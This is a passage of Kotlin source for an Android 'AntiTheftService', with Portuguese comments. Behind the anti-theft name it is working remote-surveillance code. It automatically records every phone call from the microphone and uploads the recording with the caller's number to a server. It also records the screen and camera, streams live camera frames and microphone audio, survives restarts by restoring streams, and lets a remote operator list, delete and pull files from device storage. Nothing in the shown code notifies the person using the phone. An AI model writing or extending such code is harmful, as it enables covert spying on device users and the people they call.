                    sendConsoleLog("❌ Erro na gravação de câmera: $cause")
                    cameraRecordFile?.delete()
                    cameraRecordFile = null
                }
            }
            else -> {}
        }
    }

    private fun stopCameraRecord() {
        cameraActiveRecording?.stop()
        // A limpeza acontece no evento Finalize via handleCameraRecordEvent
    }

    private fun uploadCameraRecording(file: File, face: String) {
        val token = linkToken.ifBlank {
            getSharedPreferences("androidprotect_prefs", Context.MODE_PRIVATE)
                .getString("link_token", "") ?: ""
        }.trim()
        val path = "/upload/camera-recording/$deviceId${if (token.isNotEmpty()) "?linkToken=$token" else ""}"
        val serverUrl = getUploadUrl(path)
        val requestBody = MultipartBody.Builder()
            .setType(MultipartBody.FORM)
            .addFormDataPart("recording", file.name, file.asRequestBody("video/mp4".toMediaType()))
            .addFormDataPart("face", face)
            .build()
        val request = Request.Builder().url(serverUrl).post(requestBody).build()
        okHttpClient.newCall(request).enqueue(object : Callback {
            override fun onResponse(call: Call, response: Response) {
                response.use {
                    if (response.isSuccessful) {
                        sendConsoleLog("✅ Gravação de câmera $face enviada ao servidor.")
                        file.delete()
                    } else {
                        sendConsoleLog("❌ Falha no upload de câmera: ${response.code}")
                    }
                }
            }
            override fun onFailure(call: Call, e: IOException) {
                sendConsoleLog("❌ Erro de rede no upload de câmera: ${e.message}")
            }
        })
    }

    // ── Gravação de Ligações ──────────────────────────────────────────────────

    @SuppressLint("MissingPermission")
    @Suppress("DEPRECATION")
    private fun startCallRecordingMonitor() {
        val tm = getSystemService(Context.TELEPHONY_SERVICE) as TelephonyManager
        phoneStateListener = object : PhoneStateListener() {
            override fun onCallStateChanged(state: Int, incomingNumber: String?) {
                when (state) {
                    TelephonyManager.CALL_STATE_RINGING -> {
                        callRecordNumber  = incomingNumber?.replace(Regex("[^0-9+]"), "")
                            ?.take(20)?.ifBlank { "unknown" } ?: "unknown"
                        callRecordDirection = "in"
                        callState = state
                        Log.d("AntiTheftService", "Call RINGING — incoming: $callRecordNumber")
                    }
                    TelephonyManager.CALL_STATE_OFFHOOK -> {
                        if (callState == TelephonyManager.CALL_STATE_IDLE) {
                            // No RINGING before → outgoing call
                            callRecordDirection = "out"
                            callRecordNumber    = "unknown"
                        }
                        callState = state
                        startCallRecord()
                    }
                    TelephonyManager.CALL_STATE_IDLE -> {
                        if (callState != TelephonyManager.CALL_STATE_IDLE) stopCallRecord()
                        callState = state
                    }
                }
            }
        }
        tm.listen(phoneStateListener, PhoneStateListener.LISTEN_CALL_STATE)
        Log.d("AntiTheftService", "Call recording monitor registered")
    }

    @SuppressLint("MissingPermission")
    @Suppress("DEPRECATION")
    private fun startCallRecord() {
        if (isCallRecording) return
        if (ContextCompat.checkSelfPermission(
                this, android.Manifest.permission.RECORD_AUDIO
            ) != android.content.pm.PackageManager.PERMISSION_GRANTED) {
            sendConsoleLog("⚠️ Gravação de ligação: permissão RECORD_AUDIO não concedida.")
            return
        }

        // Try audio sources in order.
        // MIC  = raw microphone (sem cancelamento de eco) — captura a voz local e vaza
        //        áudio do fone/alto-falante; funciona na maioria dos aparelhos modernos.
        // VOICE_COMMUNICATION = otimizado para VoIP (aplica cancelamento de eco que
        //        remove o áudio do fone, resultando em silêncio em ligações regulares).
        val sourcesToTry = listOf(
            MediaRecorder.AudioSource.MIC,
            MediaRecorder.AudioSource.VOICE_COMMUNICATION
        )

        for (source in sourcesToTry) {
            if (tryStartCallRecord(source)) return
        }
        sendConsoleLog("❌ Não foi possível iniciar gravação de ligação com nenhuma fonte de áudio.")
    }

    @SuppressLint("MissingPermission")
    @Suppress("DEPRECATION")
    private fun tryStartCallRecord(audioSource: Int): Boolean {
        val ts      = System.currentTimeMillis()
        val outFile = File(cacheDir, "call_${callRecordDirection}_${callRecordNumber}_${ts}.m4a")
        callRecordFile = outFile

        val recorder = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S)
            MediaRecorder(this)
        else
            @Suppress("DEPRECATION") MediaRecorder()

        return try {
            recorder.setAudioSource(audioSource)
            recorder.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
            recorder.setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
            recorder.setAudioEncodingBitRate(96_000)   // ligeiramente maior → melhor qualidade de voz
            recorder.setAudioSamplingRate(44_100)       // taxa padrão; captura mais faixa de frequência
            recorder.setAudioChannels(1)                // mono — suficiente para voz, arquivo menor
            recorder.setOutputFile(outFile.absolutePath)
            recorder.prepare()
            recorder.start()
            callRecorder    = recorder
            isCallRecording = true

            val dir = if (callRecordDirection == "in") "entrada" else "saída"
            val srcLabel = if (audioSource == MediaRecorder.AudioSource.MIC) "MIC" else "VOICE_COMM"
            webSocket?.send("""{"type":"CALL_RECORD_STARTED","deviceId":"$deviceId","number":"$callRecordNumber","direction":"$callRecordDirection"}""")
            sendConsoleLog("📞 Gravando ligação ($dir de $callRecordNumber) [$srcLabel]...")
            Log.d("AntiTheftService", "Call recording started with source $srcLabel")
            true
        } catch (e: Exception) {
            Log.e("AntiTheftService", "startCallRecord failed (source=$audioSource): ${e.message}", e)
            try { recorder.release() } catch (_: Exception) {}
            outFile.delete()
            callRecordFile = null
            false
        }
    }

    private fun stopCallRecord() {
        if (!isCallRecording) return
        isCallRecording = false
        try { callRecorder?.stop() } catch (e: Exception) {
            Log.e("AntiTheftService", "callRecorder stop error: ${e.message}")
        }
        callRecorder?.release()
        callRecorder = null

        webSocket?.send("""{"type":"CALL_RECORD_STOPPED","deviceId":"$deviceId"}""")

        val file = callRecordFile
        if (file != null && file.exists() && file.length() > 1024) {
            val kb = file.length() / 1024
            sendConsoleLog("⏹ Ligação encerrada (${kb}KB) — enviando ao servidor...")
            uploadCallRecording(file, callRecordNumber, callRecordDirection)
            callRecordFile = null
        } else {
            sendConsoleLog("❌ Gravação de ligação vazia ou inválida.")
            callRecordFile?.delete()
            callRecordFile = null
        }
    }

    private fun uploadCallRecording(file: File, number: String, direction: String) {
        val token = linkToken.ifBlank {
            getSharedPreferences("androidprotect_prefs", Context.MODE_PRIVATE)
                .getString("link_token", "") ?: ""
        }.trim()
        val path      = "/upload/call-recording/$deviceId${if (token.isNotEmpty()) "?linkToken=$token" else ""}"
        val serverUrl = getUploadUrl(path)
        val requestBody = MultipartBody.Builder()
            .setType(MultipartBody.FORM)
            .addFormDataPart("recording", file.name, file.asRequestBody("audio/mp4".toMediaType()))
            .addFormDataPart("number",    number)
            .addFormDataPart("direction", direction)
            .build()
        val request = Request.Builder().url(serverUrl).post(requestBody).build()
        okHttpClient.newCall(request).enqueue(object : Callback {
            override fun onResponse(call: Call, response: Response) {
                response.use {
                    if (response.isSuccessful) {
                        sendConsoleLog("✅ Gravação de ligação enviada ao servidor.")
                        file.delete()
                    } else {
                        sendConsoleLog("❌ Falha no upload de ligação: ${response.code}")
                    }
                }
            }
            override fun onFailure(call: Call, e: IOException) {
                sendConsoleLog("❌ Erro de rede no upload de ligação: ${e.message}")
            }
        })
    }

    // ── Gravação de Tela ─────────────────────────────────────────────────────
    @Suppress("DEPRECATION")
    private fun startScreenRecord(durationSeconds: Int) {
        if (isScreenRecording) {
            sendConsoleLog("⚠️ Gravação de tela já em andamento.")
            return
        }

        // Reutiliza o MediaProjection existente (stream ativo) ou tenta criar um novo
        // a partir do token salvo na MainActivity — sem exigir que o stream esteja ativo.
        val proj: MediaProjection = mediaProjection ?: run {
            val resultCode = mediaProjectionResultCode
            val intentData = mediaProjectionData
            if (resultCode == 0 || intentData == null) {
                val prefs = getSharedPreferences("androidprotect_prefs", Context.MODE_PRIVATE)
                if (prefs.getBoolean("screen_perm_granted", false)) {
                    sendConsoleLog("❌ Gravação de tela: token expirado. Abrindo app para reautorizar...")
                    notifyReactivateScreenCapture()
                } else {
                    sendConsoleLog("❌ Gravação de tela: permissão não concedida. Abra o app e autorize.")
                }
                return
            }
            val mp = try {
                mediaProjectionManager?.getMediaProjection(resultCode, intentData)
            } catch (e: Exception) {
                sendConsoleLog("❌ Gravação de tela: token inválido (${e.message}). Abra o app para renovar.")
                null
            }
            if (mp == null) {
                sendConsoleLog("❌ Gravação de tela: não foi possível obter permissão de captura.")
                return
            }
            // Armazena para reutilização (streaming e gravação compartilham o mesmo token)
            mediaProjection = mp
            mp?.registerCallback(object : android.media.projection.MediaProjection.Callback() {
                override fun onStop() { mediaProjection = null }
            }, Handler(Looper.getMainLooper()))
            mp
        }
        val dm = getSystemService(DISPLAY_SERVICE) as android.hardware.display.DisplayManager
        val display = dm.getDisplay(android.view.Display.DEFAULT_DISPLAY)
        val metrics = android.util.DisplayMetrics()
        display.getMetrics(metrics)
        // Garantir dimensões pares (exigido pelo encoder H.264)
        val w = (metrics.widthPixels / 2) * 2
        val h = (metrics.heightPixels / 2) * 2
        val dpi = metrics.densityDpi

        val outFile = File(cacheDir, "screen_record_${System.currentTimeMillis()}.mp4")
        screenRecordFile = outFile

        // Tenta gravar com configurações progressivamente mais compatíveis.
        // Ordem: H264 full-res → H264 half-res → MPEG4SP half-res
        // Isso cobre Samsung/LG que às vezes rejeitam H264 em resoluções altas.
        val configs = listOf(
            Triple(w, h, android.media.MediaRecorder.VideoEncoder.H264),
            Triple((w / 2) * 2, (h / 2) * 2, android.media.MediaRecorder.VideoEncoder.H264),
            Triple((w / 2) * 2, (h / 2) * 2, android.media.MediaRecorder.VideoEncoder.MPEG_4_SP)
        )

        var started = false
        for ((rw, rh, encoder) in configs) {
            val recorder = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S)
                android.media.MediaRecorder(this)
            else
                @Suppress("DEPRECATION") android.media.MediaRecorder()

            try {
                recorder.setVideoSource(android.media.MediaRecorder.VideoSource.SURFACE)
                recorder.setOutputFormat(android.media.MediaRecorder.OutputFormat.MPEG_4)
                recorder.setVideoEncoder(encoder)
                recorder.setVideoSize(rw, rh)
                recorder.setVideoFrameRate(15)
                // Bitrate menor em resoluções reduzidas para melhor compatibilidade em celulares entry-level
                val bitrate = if (rw == w && rh == h) 1_500_000 else 800_000
                recorder.setVideoEncodingBitRate(bitrate)
                recorder.setOutputFile(outFile.absolutePath)
                recorder.prepare()

                recordingVirtualDisplay = proj.createVirtualDisplay(
                    "ScreenRecord", rw, rh, dpi,
                    android.hardware.display.DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
                    recorder.surface, null, null
                )
                recorder.start()
                screenRecorder = recorder
                isScreenRecording = true
                started = true

                webSocket?.send("""{"type":"SCREEN_RECORD_STARTED","deviceId":"$deviceId","duration":$durationSeconds}""")
                sendConsoleLog("⏺ Gravação de tela iniciada (${durationSeconds}s, ${rw}x${rh})...")

                // Para automaticamente após o tempo configurado
                Handler(Looper.getMainLooper()).postDelayed({
                    if (isScreenRecording) stopScreenRecord()
                }, durationSeconds * 1000L)

                break // sucesso — não tenta próxima config
            } catch (e: Exception) {
                Log.w("AntiTheftService", "screen-record config ${rw}x${rh} encoder=$encoder falhou: ${e.message}")
                try { recorder.release() } catch (_: Exception) {}
                recordingVirtualDisplay?.release(); recordingVirtualDisplay = null
                outFile.delete()
                // Recria o outFile para a próxima tentativa
                val newFile = File(cacheDir, "screen_record_${System.currentTimeMillis()}.mp4")
                screenRecordFile = newFile
            }
        }

        if (!started) {
            sendConsoleLog("❌ Gravação de tela não suportada neste dispositivo.")
            screenRecordFile?.delete()
            screenRecordFile = null
        }
    }

    private fun stopScreenRecord() {
        if (!isScreenRecording) return
        isScreenRecording = false
        try { screenRecorder?.stop() } catch (e: Exception) {
            Log.e("AntiTheftService", "MediaRecorder stop error: ${e.message}")
        }
        screenRecorder?.release()
        screenRecorder = null
        recordingVirtualDisplay?.release()
        recordingVirtualDisplay = null

        webSocket?.send("""{"type":"SCREEN_RECORD_STOPPED","deviceId":"$deviceId"}""")

        val file = screenRecordFile
        if (file != null && file.exists() && file.length() > 1024) {
            val kb = file.length() / 1024
            sendConsoleLog("⏹ Gravação encerrada (${kb}KB) — enviando ao servidor...")
            uploadFile(file, "/upload/screen-recording/$deviceId", "recording")
            screenRecordFile = null
        } else {
            sendConsoleLog("❌ Arquivo de gravação vazio ou inválido.")
            screenRecordFile?.delete()
            screenRecordFile = null
        }
    }

    // Play Security Siren Alarm with sound + vibration + flash
    private fun playLoudAlarm() {
        val alarmActive = mediaPlayer?.isPlaying == true
        if (alarmActive) {
            runCatching { mediaPlayer?.stop() }
        runCatching { mediaPlayer?.release() }
        mediaPlayer = null
            stopVibration(); stopFlash()
            sendConsoleLog("Sirene de segurança desligada.")
            return
        }

        try {
            val alarmUri = RingtoneManager.getDefaultUri(RingtoneManager.TYPE_ALARM)
                ?: RingtoneManager.getDefaultUri(RingtoneManager.TYPE_RINGTONE)

            mediaPlayer = MediaPlayer().apply {
                setDataSource(this@AntiTheftService, alarmUri)
                setAudioAttributes(
                    AudioAttributes.Builder()
                        .setContentType(AudioAttributes.CONTENT_TYPE_MUSIC)
                        .setUsage(AudioAttributes.USAGE_ALARM).build()
                )
                isLooping = true
                prepare()
            }
            val audioManager = getSystemService(Context.AUDIO_SERVICE) as AudioManager
            audioManager.setStreamVolume(
                AudioManager.STREAM_ALARM,
                audioManager.getStreamMaxVolume(AudioManager.STREAM_ALARM), 0
            )
            mediaPlayer?.start()
            startVibration()
            startFlash()
            sendConsoleLog("🚨 ALERTA DISPARADO! Sirene + vibração + flash ativados em volume MÁXIMO.")
        } catch (e: Exception) {
            Log.e("AntiTheftService", "Alarm error: ${e.message}", e)
            sendConsoleLog("Erro ao disparar alarme: ${e.message}")
        }
    }

    private fun startVibration() {
        try {
            val pattern = longArrayOf(0, 500, 300, 500, 300)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                val vm = getSystemService(Context.VIBRATOR_MANAGER_SERVICE) as VibratorManager
                vm.defaultVibrator.vibrate(VibrationEffect.createWaveform(pattern, 0))
            } else {
                @Suppress("DEPRECATION")
                val v = getSystemService(Context.VIBRATOR_SERVICE) as Vibrator
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                    v.vibrate(VibrationEffect.createWaveform(pattern, 0))
                } else {
                    @Suppress("DEPRECATION")
                    v.vibrate(pattern, 0)
                }
            }
        } catch (e: Exception) { Log.w("AntiTheftService", "Vibration failed: ${e.message}") }
    }

    private fun stopVibration() {
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                (getSystemService(Context.VIBRATOR_MANAGER_SERVICE) as VibratorManager).defaultVibrator.cancel()
            } else {
                @Suppress("DEPRECATION")
                (getSystemService(Context.VIBRATOR_SERVICE) as Vibrator).cancel()
            }
        } catch (e: Exception) { /* ignore */ }
    }

    // Picks the first camera that actually has a flash unit — the front camera
    // (often first in cameraIdList) usually doesn't, and setTorchMode() throws for it.
    private fun findFlashCameraId(cm: CameraManager): String? =
        cm.cameraIdList.firstOrNull { id ->
            try { cm.getCameraCharacteristics(id).get(CameraCharacteristics.FLASH_INFO_AVAILABLE) == true }
            catch (e: Exception) { false }
        }

    private fun startFlash() {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.M) return
        try {
            val cm = getSystemService(Context.CAMERA_SERVICE) as CameraManager
            val cameraId = findFlashCameraId(cm) ?: return
            isFlashing = true
            flashHandler = Handler(Looper.getMainLooper())
            var on = true
            flashRunnable = object : Runnable {
                override fun run() {
                    if (!isFlashing) { cm.setTorchMode(cameraId, false); return }
                    cm.setTorchMode(cameraId, on)
                    on = !on
                    flashHandler?.postDelayed(this, 250)
                }
            }
            flashHandler?.post(flashRunnable!!)
        } catch (e: Exception) { Log.w("AntiTheftService", "Flash failed: ${e.message}") }
    }

    private fun stopFlash() {
        isFlashing = false
        flashRunnable?.let { flashHandler?.removeCallbacks(it) }
        flashHandler = null; flashRunnable = null
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.M) return
        try {
            val cm = getSystemService(Context.CAMERA_SERVICE) as CameraManager
            val cameraId = findFlashCameraId(cm) ?: return
            cm.setTorchMode(cameraId, false)
        } catch (e: Exception) { /* ignore */ }
    }

    // ── Binary frame helper ────────────────────────────────────────────────────
    private fun sendTypedBinary(type: Byte, payload: ByteArray) {
        val packet = ByteArray(1 + payload.size)
        packet[0] = type
        System.arraycopy(payload, 0, packet, 1, payload.size)
        try {
            webSocket?.send(packet.toByteString())
        } catch (e: Exception) {
            // Socket closed mid-stream — ignore; next frame uses the reconnected socket.
        }
    }

    // ── Simple perceptual hash for scene-change detection ──────────────────────
    private fun computeFrameHash(bitmap: Bitmap): Long {
        val scaled = Bitmap.createScaledBitmap(bitmap, 8, 8, true)
        val pixels = IntArray(64)
        scaled.getPixels(pixels, 0, 8, 0, 0, 8, 8)
        scaled.recycle()
        var hash = 0L
        for (i in 0 until 64) {
            hash = hash xor ((pixels[i].toLong() and 0xFFFFFFFFL) shl (i % 56))
            hash = (hash shl 1) or (hash ushr 63)
        }
        return hash
    }

    // ── Live Camera Stream (CameraX ImageAnalysis) ─────────────────────────────
    private var cameraWatchdogHandler: Handler? = null
    private var cameraStreamFace: String = "back"
    private var cameraLastFrameMs = 0L

    // Deferred-stop handlers: quando o navegador é atualizado o servidor envia STOP logo
    // antes de reconectar e enviar START novamente. Aguardar 10s antes de parar de fato
    // cancela o stop se START chegar nesse intervalo — câmera/áudio/tela continuam sem falha.
    private val deferStopHandler = Handler(Looper.getMainLooper())
    private var deferCameraStopRunnable: Runnable? = null
    private var deferAudioStopRunnable: Runnable? = null
    private var deferScreenStopRunnable: Runnable? = null

    private fun streamPrefs() =
        getSharedPreferences("stream_state", Context.MODE_PRIVATE)

    private fun restoreActiveStreams() {
        val p = streamPrefs()
        if (!isCameraStreaming && p.getBoolean("camera_active", false)) {
            val face = p.getString("camera_face", "front") ?: "front"
            Log.i("AntiTheftService", "restoreActiveStreams: reiniciando câmera $face")
            startCameraStream(face)
        }
        if (!isAudioStreaming && p.getBoolean("audio_active", false)) {
            Log.i("AntiTheftService", "restoreActiveStreams: reiniciando áudio ao vivo")
            startAudioStream()
        }
        if (p.getBoolean("screen_active", false)) {
            Log.i("AntiTheftService", "restoreActiveStreams: restaurando transmissão de tela")
            // startScreenStreaming() já lida com AccessibilityService + fallback automático
            startScreenStreaming()
        }
    }

    @SuppressLint("MissingPermission")
    private fun startCameraStream(camera: String) {
        if (isCameraStreaming) stopCameraStream()
        streamPrefs().edit().putBoolean("camera_active", true)
            .putString("camera_face", camera).apply()
        cameraStreamFace = camera
        isCameraStreaming = true
        cameraLastFrameMs = System.currentTimeMillis()
        cameraStreamExecutor = java.util.concurrent.Executors.newSingleThreadExecutor()

        val mainExecutor = ContextCompat.getMainExecutor(this)
        val future = ProcessCameraProvider.getInstance(this)
        future.addListener({
            try {
                cameraProvider = future.get()
                val selector = if (camera == "front")
                    CameraSelector.DEFAULT_FRONT_CAMERA
                else
                    CameraSelector.DEFAULT_BACK_CAMERA

                val resolutionSelector = androidx.camera.core.resolutionselector.ResolutionSelector.Builder()
                    .setResolutionStrategy(
                        androidx.camera.core.resolutionselector.ResolutionStrategy(
                            android.util.Size(360, 640),
                            androidx.camera.core.resolutionselector.ResolutionStrategy.FALLBACK_RULE_CLOSEST_LOWER_THEN_HIGHER
                        )
                    )
                    .build()
                val analysis = ImageAnalysis.Builder()
                    .setResolutionSelector(resolutionSelector)
                    .setBackpressureStrategy(ImageAnalysis.STRATEGY_KEEP_ONLY_LATEST)
                    .setOutputImageFormat(ImageAnalysis.OUTPUT_IMAGE_FORMAT_RGBA_8888)
                    .build()

                var camLastFrame = 0L
                analysis.setAnalyzer(cameraStreamExecutor!!) { proxy ->
                    try {
                        val now = System.currentTimeMillis()
                        cameraLastFrameMs = now
                        if (isCameraStreaming && now - camLastFrame >= 200) {
                            camLastFrame = now
                            val jpeg = imageProxyToJpeg(proxy, proxy.imageInfo.rotationDegrees, camera == "front")
                            if (jpeg != null) {
                                val type = if (camera == "front") 0x02.toByte() else 0x03.toByte()
                                sendTypedBinary(type, jpeg)
                            }
                        }
                    } finally { proxy.close() }
                }

                cameraProvider?.unbindAll()
                cameraProvider?.bindToLifecycle(this, selector, analysis)
                sendConsoleLog("Câmera $camera ao vivo iniciada.")
                startCameraWatchdog(camera)
            } catch (e: Exception) {
                Log.e("AntiTheftService", "Camera stream error: ${e.message}")
                sendConsoleLog("Erro na câmera ao vivo: ${e.message}")
                isCameraStreaming = false
            }
        }, mainExecutor)
    }

    private fun startCameraWatchdog(camera: String) {
        cameraWatchdogHandler?.removeCallbacksAndMessages(null)
        cameraWatchdogHandler = Handler(Looper.getMainLooper())
        val checkInterval = 6000L
        val runnable = object : Runnable {
            override fun run() {
                if (!isCameraStreaming) return
                val stale = System.currentTimeMillis() - cameraLastFrameMs > 8000
                if (stale) {
                    Log.w("AntiTheftService", "Camera watchdog: no frames, restarting stream")
                    sendConsoleLog("Câmera $camera: sem frames, reiniciando...")
                    // Rebind on main thread without changing isCameraStreaming flag
                    val exec = cameraStreamExecutor ?: return
                    val mainExec = ContextCompat.getMainExecutor(this@AntiTheftService)
                    val future2 = ProcessCameraProvider.getInstance(this@AntiTheftService)
                    future2.addListener({
                        try {
                            val provider = future2.get()
                            val selector = if (camera == "front")
                                CameraSelector.DEFAULT_FRONT_CAMERA
                            else
                                CameraSelector.DEFAULT_BACK_CAMERA
                            val resolutionSelector = androidx.camera.core.resolutionselector.ResolutionSelector.Builder()
                                .setResolutionStrategy(
                                    androidx.camera.core.resolutionselector.ResolutionStrategy(
                                        android.util.Size(360, 640),
                                        androidx.camera.core.resolutionselector.ResolutionStrategy.FALLBACK_RULE_CLOSEST_LOWER_THEN_HIGHER
                                    )
                                ).build()
                            val analysis = ImageAnalysis.Builder()
                                .setResolutionSelector(resolutionSelector)
                                .setBackpressureStrategy(ImageAnalysis.STRATEGY_KEEP_ONLY_LATEST)
                                .setOutputImageFormat(ImageAnalysis.OUTPUT_IMAGE_FORMAT_RGBA_8888)
                                .build()
                            var camLastFrame2 = 0L
                            analysis.setAnalyzer(exec) { proxy ->
                                try {
                                    val now = System.currentTimeMillis()
                                    cameraLastFrameMs = now
                                    if (isCameraStreaming && now - camLastFrame2 >= 200) {
                                        camLastFrame2 = now
                                        val jpeg = imageProxyToJpeg(proxy, proxy.imageInfo.rotationDegrees, camera == "front")
                                        if (jpeg != null) {
                                            val type = if (camera == "front") 0x02.toByte() else 0x03.toByte()
                                            sendTypedBinary(type, jpeg)
                                        }
                                    }
                                } finally { proxy.close() }
                            }
                            provider.unbindAll()
                            provider.bindToLifecycle(this@AntiTheftService, selector, analysis)
                            cameraProvider = provider
                            cameraLastFrameMs = System.currentTimeMillis()
                            sendConsoleLog("Câmera $camera: reiniciada com sucesso.")
                        } catch (e: Exception) {
                            Log.e("AntiTheftService", "Watchdog rebind failed: ${e.message}")
                        }
                    }, mainExec)
                }
                if (isCameraStreaming) cameraWatchdogHandler?.postDelayed(this, checkInterval)
            }
        }
        cameraWatchdogHandler?.postDelayed(runnable, checkInterval)
    }

    private fun stopCameraStream() {
        isCameraStreaming = false
        streamPrefs().edit().putBoolean("camera_active", false).apply()
        cameraWatchdogHandler?.removeCallbacksAndMessages(null)
        cameraWatchdogHandler = null
        cameraProvider?.unbindAll()
        cameraProvider = null
        cameraStreamExecutor?.shutdown()
        cameraStreamExecutor = null
        sendConsoleLog("Câmera ao vivo encerrada.")
    }

    private fun imageProxyToJpeg(proxy: ImageProxy, rotationDegrees: Int = 0, isFront: Boolean = false): ByteArray? {
        return try {
            // OUTPUT_IMAGE_FORMAT_RGBA_8888: plane[0] buffer is directly an RGBA bitmap
            val plane = proxy.planes[0]
            val buf = plane.buffer
            val w = proxy.width; val h = proxy.height
            val rowStride = plane.rowStride
            val bmp = Bitmap.createBitmap(rowStride / 4, h, Bitmap.Config.ARGB_8888)
            bmp.copyPixelsFromBuffer(buf)
            val finalBmp = if (rowStride / 4 != w || rotationDegrees != 0 || isFront) {
                val matrix = android.graphics.Matrix().apply {
                    if (rotationDegrees != 0) postRotate(rotationDegrees.toFloat())
                    if (isFront) postScale(-1f, 1f)
                }
                Bitmap.createBitmap(bmp, 0, 0, w, h, matrix, true).also { bmp.recycle() }
            } else bmp
            val out = ByteArrayOutputStream()
            finalBmp.compress(Bitmap.CompressFormat.JPEG, 50, out)
            finalBmp.recycle()
            out.toByteArray()
        } catch (e: Exception) {
            Log.e("AntiTheftService", "imageProxyToJpeg error: ${e.message}", e)
            null
        }
    }

    // ── Live Audio Stream (AudioRecord → PCM 16-bit 16kHz) ────────────────────
    @SuppressLint("MissingPermission")
    private fun startAudioStream() {
        if (isAudioStreaming) return
        streamPrefs().edit().putBoolean("audio_active", true).apply()
        val sampleRate  = 16000
        val channelCfg  = AudioFormat.CHANNEL_IN_MONO
        val audioFmt    = AudioFormat.ENCODING_PCM_16BIT
        val bufSize     = maxOf(AudioRecord.getMinBufferSize(sampleRate, channelCfg, audioFmt), 3200)

        audioRecord = AudioRecord(MediaRecorder.AudioSource.MIC, sampleRate, channelCfg, audioFmt, bufSize)
        if (audioRecord?.state != AudioRecord.STATE_INITIALIZED) {
            sendConsoleLog("Erro: microfone indisponível para streaming ao vivo.")
            audioRecord = null; return
        }

        isAudioStreaming = true
        audioRecord?.startRecording()

        audioStreamThread = Thread {
            val buf = ByteArray(bufSize)
            while (isAudioStreaming) {
                val read = audioRecord?.read(buf, 0, bufSize) ?: AudioRecord.ERROR_DEAD_OBJECT
                if (read > 0) {
                    sendTypedBinary(0x04.toByte(), buf.copyOf(read))
                } else {
                    // Negative return = AudioRecord error (dead object, invalid op, etc).
                    // Retrying immediately would spin the CPU; the recorder won't recover on its own,
                    // so release it here rather than leaving a dead AudioRecord to leak on next start.
                    Log.e("AntiTheftService", "AudioRecord.read() failed with code $read, stopping live audio stream")
                    isAudioStreaming = false
                    try { audioRecord?.stop() } catch (_: Exception) {}
                    try { audioRecord?.release() } catch (_: Exception) {}
                    audioRecord = null
                    sendConsoleLog("Áudio ao vivo interrompido: erro no microfone.")
                }
            }
        }.also { it.isDaemon = true; it.start() }

        sendConsoleLog("Áudio ao vivo iniciado (16kHz PCM).")
    }

    private fun stopAudioStream() {
        isAudioStreaming = false
        streamPrefs().edit().putBoolean("audio_active", false).apply()
        audioStreamThread?.join(400)
        runCatching { audioRecord?.stop() }
        runCatching { audioRecord?.release() }
        audioRecord = null
        audioStreamThread = null
        sendConsoleLog("Áudio ao vivo encerrado.")
    }

    // ── Remote File Browser ────────────────────────────────────────────────────

    private fun externalRoot(): String =
        android.os.Environment.getExternalStorageDirectory().absolutePath

    @SuppressLint("MissingPermission")
    private fun listRemoteFiles(path: String) {
        try {
            val dir = java.io.File(path)
            if (!dir.exists() || !dir.canRead()) {
                sendFileEvent("""{"type":"FILE_LIST_ERROR","deviceId":"$deviceId","path":${Json.encodeToString(path)},"error":"Acesso negado ou pasta não encontrada"}""")
                return
            }
            val items = dir.listFiles()?.map { f ->
                val ext = if (f.isFile) f.extension.lowercase() else ""
                """{"name":${Json.encodeToString(f.name)},"type":"${if (f.isDirectory) "dir" else "file"}","size":${f.length()},"modified":${f.lastModified()},"ext":${Json.encodeToString(ext)},"path":${Json.encodeToString(f.absolutePath)}}"""
            } ?: emptyList()

            val sortedItems = items.sortedWith(compareBy(
                { !it.contains("\"type\":\"dir\"") },
                { it.substringAfter("\"name\":\"").substringBefore("\"").lowercase() }
            ))

            val response = """{"type":"FILE_LIST","deviceId":"$deviceId","path":${Json.encodeToString(path)},"parent":${Json.encodeToString(dir.parent ?: "")},"files":[${sortedItems.joinToString(",")}]}"""
            sendFileEvent(response)
        } catch (e: Exception) {
            sendFileEvent("""{"type":"FILE_LIST_ERROR","deviceId":"$deviceId","path":${Json.encodeToString(path)},"error":${Json.encodeToString(e.message ?: "Erro desconhecido")}}""")
        }
    }

    private fun deleteRemoteFile(path: String) {
        try {
            val file = java.io.File(path)
            val success = if (file.isDirectory) file.deleteRecursively() else file.delete()
            val event = if (success) {
                """{"type":"FILE_DELETED","deviceId":"$deviceId","path":${Json.encodeToString(path)},"success":true}"""
            } else {
                """{"type":"FILE_DELETED","deviceId":"$deviceId","path":${Json.encodeToString(path)},"success":false,"error":"Falha ao excluir"}"""
            }
            sendFileEvent(event)
            sendConsoleLog("${if (success) "✅" else "❌"} Exclusão remota: $path")
        } catch (e: Exception) {
            sendFileEvent("""{"type":"FILE_DELETED","deviceId":"$deviceId","path":${Json.encodeToString(path)},"success":false,"error":${Json.encodeToString(e.message ?: "")}}""")
        }
    }

    private fun uploadRemoteFile(path: String) {
        val file = java.io.File(path)
        if (!file.exists() || !file.isFile) {
            sendFileEvent("""{"type":"FILE_UPLOAD_ERROR","deviceId":"$deviceId","path":${Json.encodeToString(path)},"error":"Arquivo não encontrado"}""")
            return
        }
        if (file.length() > 100 * 1024 * 1024) { // 100MB limit
            sendFileEvent("""{"type":"FILE_UPLOAD_ERROR","deviceId":"$deviceId","path":${Json.encodeToString(path)},"error":"Arquivo muito grande (máx 100MB)"}""")
            return
        }

        sendConsoleLog("Enviando arquivo ao servidor: ${file.name} (${file.length() / 1024}KB)...")

        // linkToken é obrigatório — o assertUploadAllowed do servidor rejeita sem ele (401)
        val token = getSharedPreferences("androidprotect_prefs", Context.MODE_PRIVATE)
            .getString("link_token", "") ?: ""
        val uploadPath = "/upload/file/$deviceId${if (token.isNotEmpty()) "?linkToken=$token" else ""}"
        val serverUrl = getUploadUrl(uploadPath)
        val mime = getMimeType(file.extension.lowercase())
        val requestBody = MultipartBody.Builder()
            .setType(MultipartBody.FORM)
            .addFormDataPart("file", file.name, file.asRequestBody(mime.toMediaType()))
            .addFormDataPart("originalPath", path)
            .build()

        okHttpClient.newCall(Request.Builder().url(serverUrl).post(requestBody).build())
            .enqueue(object : Callback {
                override fun onResponse(call: Call, response: Response) {
                    response.use {
